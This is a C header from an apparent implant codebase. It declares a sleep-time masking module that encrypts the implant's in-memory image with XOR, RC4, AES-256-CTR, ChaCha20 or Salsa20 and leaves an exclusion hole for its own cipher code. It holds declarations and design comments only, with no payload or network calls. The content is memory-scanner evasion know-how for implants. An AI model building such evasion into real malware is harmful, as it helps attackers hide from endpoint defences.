#ifndef IMPLANT_SLEEP_CIPHER_H
#define IMPLANT_SLEEP_CIPHER_H

/*
 * Sleep-time ciphers for the mask axis (HALITE_SLEEP_MASK).
 *
 * All modes are symmetric keystream ciphers over the image: one call
 * over a range masks it, the SAME call unmasks it (the counter resets
 * on every entry, and a fresh random key is generated per sleep, so no
 * keystream ever repeats within a build):
 *
 *   xor      single-byte XOR (the classic cheap mask)
 *   rc4      advapi32 SystemFunction032 (external; the callers keep
 *            their own cached pointer - the ctx carries key material
 *            only)
 *   aes      AES-256-CTR (in-image implementation; the S-box is
 *            generated at init and the key schedule pre-expanded, so
 *            the cipher loop touches nothing but stack data and its
 *            own excluded code)
 *   chacha20 ChaCha20 (RFC 8439 layout: 256-bit key, zero nonce,
 *            32-bit counter from 0)
 *   salsa20  Salsa20 (256-bit key, 64-bit zero nonce, 64-bit counter
 *            from 0)
 *
 * LAYOUT INVARIANT (load-bearing): every function here that runs
 * WHILE the image is encrypted - mask_cipher_pass and the block
 * functions it dispatches to - is named mask_* and noinline, so the
 * PIC linker's SORT(.text$*) (tools/geode.ld) keeps them adjacent.
 * sleep_cipher_exclusion computes the plaintext hole around the
 * caller's own engine/recovery helper AND every mask_* function in
 * this module, so the union covers the whole in-window code whatever
 * its size (check the spread with: nm --print-size on the linked
 * blob, grep mask_ - a wide spread only widens the hole). The setup
 * helpers (sbox generation, key expansion) run only while the image
 * is readable and carry no prefix.
 *
 * Nothing in this module calls the CRT or the implant's mem* helpers:
 * while the window is open only excluded image code and external DLL
 * code may run, so every loop is written out. The module also stays
 * free of pic_api.h/windows.h (beyond the mode constants), which is
 * what lets tools/ciphertest.c build and KAT it natively.
 */

#include <stddef.h>
#include <stdint.h>

#include "sleep_modes.h" /* SLEEP_MASK_* modes (windows.h-free) */

#define SLEEP_CIPHER_KEY_LEN 32 /* widest key (aes/chacha20/salsa20) */

typedef struct {
    int mode;
    uint8_t key[SLEEP_CIPHER_KEY_LEN];
    /* AES-256 pre-computed at init. The context lives on the CALLER's
     * stack (outside the image), so the cipher loop reads nothing
     * image-resident. */
    uint8_t sbox[256];
    uint8_t sched[240]; /* 60 round-key words, AES-256 */
    /* Keystream counter (aes/chacha20/salsa20). RESET on every pass
     * entry so the same call over the same range masks and unmasks. */
    uint64_t counter;
    /* Exclusion hole [hole_lo, hole_hi): image pages left in the
     * clear (the cipher's own code + the caller's engine/recovery
     * helper). hole_hi <= hole_lo means no hole. Set by
     * sleep_cipher_exclusion before the window opens. */
    uintptr_t hole_lo, hole_hi;
} sleep_cipher_ctx;

/* Fresh random key for *mode* (32 bytes from the implant PRNG; xor
 * uses key[0], rc4 the first 16) + AES-256 sbox/key-schedule setup
 * when mode is SLEEP_MASK_AES. (The rc4 callers keep their own cached,
 * correctly-typed SystemFunction032 pointer - the context only carries
 * the key material.) */
void sleep_cipher_init(sleep_cipher_ctx *ctx, int mode);

/* Same, with caller-supplied key material (host-side KAT tests). */
void sleep_cipher_setkey(sleep_cipher_ctx *ctx, int mode,
                         const uint8_t key[SLEEP_CIPHER_KEY_LEN]);

/* XORs [buf, buf+len) with the keystream for ctx->key, skipping the
 * context's exclusion hole. Symmetric: the counter resets on entry,
 * so the same call over the same range masks and unmasks. For the
 * keystream modes (aes/chacha20/salsa20) the stream runs CONTINUOUSLY
 * across the hole (masked bytes only consume keystream). noinline +
 * mask_* name are load-bearing - see the layout invariant above. */
void mask_cipher_pass(sleep_cipher_ctx *ctx, uint8_t *buf, size_t len);

/* Exclusion range [lo, hi): the plaintext hole that covers *fn_caller*
 * (the caller's own engine / recovery helper) plus every function of
 * THIS module that may run while the image is encrypted (the pass and
 * the three block functions). Those five anchors are adjacent in the
 * PIC build (SORT(.text$*) in tools/geode.ld) and near-adjacent in the
 * exe build (one .text section per object, link order), so the union
 * of their slack windows is one tight interval; in the worst case it
 * is wider, which only over-excludes. Window per anchor (the recipe
 * sleep_mask.c has always used): two pages below the anchor's page
 * through two-to-three pages above it. */
void sleep_cipher_exclusion(uintptr_t fn_caller, uint8_t *img_base,
                            size_t img_size, uintptr_t *lo_out,
                            uintptr_t *hi_out);

/* ---- block functions (pure; also the KAT surface in
 * tools/ciphertest.c). All named mask_*: they run (indirectly) inside
 * the encrypted window, so the layout invariant above covers them. */

/* AES-256 single-block encryption (FIPS-197). */
void mask_aes_block(const sleep_cipher_ctx *ctx, const uint8_t in[16],
                    uint8_t out[16]);

/* ChaCha20 block function (RFC 8439 section 2.3). */
void mask_chacha20_block(const uint8_t key[32], uint32_t counter,
                         const uint8_t nonce[12], uint8_t out[64]);

/* Salsa20 core: 20 rounds over a 64-byte input block laid out as
 * constants/key/nonce/counter for a 256-bit key (the stream cipher's
 * block for zero nonce + 64-bit counter). */
void mask_salsa20_block(const uint8_t key[32], uint64_t counter,
                        const uint8_t nonce[8], uint8_t out[64]);

#endif /* IMPLANT_SLEEP_CIPHER_H */
